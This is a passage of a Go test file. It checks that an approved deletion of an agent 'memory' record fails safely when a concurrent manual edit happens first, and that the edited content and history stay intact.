	return h.evolutionApplyHandler.Execute(ctx, approval)
}

func TestEvolutionDeleteApprovalRaceKeepsMemory(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	msg := autoTestMessage(t, env, env.topic.ID, "请确认永久删除旧测试记忆项", store.ChannelPublic, store.SenderUser, nil)
	autoOn := true
	mem, err := env.mgr.CreateMemory(env.ctx, companion.CreateMemoryInput{
		Title: "并发删除记忆", Prompt: "p", MaxChars: 200, VisibleAgents: []string{"agent-a"}, AutoUpdate: &autoOn, Content: "待删除旧内容",
	})
	if err != nil {
		t.Fatalf("CreateMemory: %v", err)
	}
	payload := map[string]any{
		"targetType": "memory", "targetId": mem.ID, "baseVersion": mem.Version, "delete": true,
		"evidence": []map[string]any{{"topicId": env.topic.ID, "messageId": msg.ID}},
	}
	code, created, body := env.propose(payload)
	if code != http.StatusCreated {
		t.Fatalf("delete propose: %d %s", code, body)
	}
	assertAutoCard(t, env, created)
	var mutated bool
	probe := &deleteRaceProbeHandler{
		evolutionApplyHandler: &evolutionApplyHandler{server: env.srv},
		mutate: func() {
			edited := "审批后人工修改的新内容"
			_, err := env.mgr.UpdateMemory(env.ctx, mem.ID, companion.UpdateMemoryInput{Content: &edited, ExpectedVersion: &mem.Version})
			if err != nil {
				t.Errorf("concurrent manual edit: %v", err)
				return
			}
			mutated = true
		},
	}
	env.eng.RegisterApprovalHandler(probe)
	code, settled, body := env.resolve(created.ID, map[string]any{"decision": "approve"}, nil)
	if code != http.StatusOK {
		t.Fatalf("resolve raced delete: %d %s", code, body)
	}
	if !mutated {
		t.Fatalf("probe did not mutate memory between preflight and execute")
	}
	if settled.Status != store.ApprovalApproved || settled.ExecStatus != store.ApprovalExecFailed {
		t.Fatalf("raced delete must be recorded as failed, got %+v", settled)
	}
	snap, err := env.mgr.Snapshot(env.ctx)
	if err != nil {
		t.Fatalf("Snapshot: %v", err)
	}
	found := false
	for _, m := range snap.Memories {
		if m.ID == mem.ID {
			found = true
			if m.Content != "审批后人工修改的新内容" {
				t.Fatalf("raced delete corrupted manual edit: %+v", m)
			}
		}
	}
	if !found {
		t.Fatalf("raced delete removed edited memory")
	}
	hist, err := env.mgr.GetMemoryHistory(env.ctx, mem.ID)
	if err != nil || len(hist.History) == 0 {
		t.Fatalf("raced delete dropped history: %+v err=%v", hist, err)
	}
	// A second resolve must not retry execution on the failed approval record.
	_, _, _ = env.resolve(created.ID, map[string]any{"decision": "approve"}, nil)
	if probe.executed != 1 {
		t.Fatalf("failed delete approval must not retry execution: executed=%d", probe.executed)
	}
	after, _ := env.st.GetApproval(env.ctx, created.ID)
	if after.ExecStatus != store.ApprovalExecFailed {
		t.Fatalf("failed approval must stay failed after retry attempt: %+v", after)
	}
}
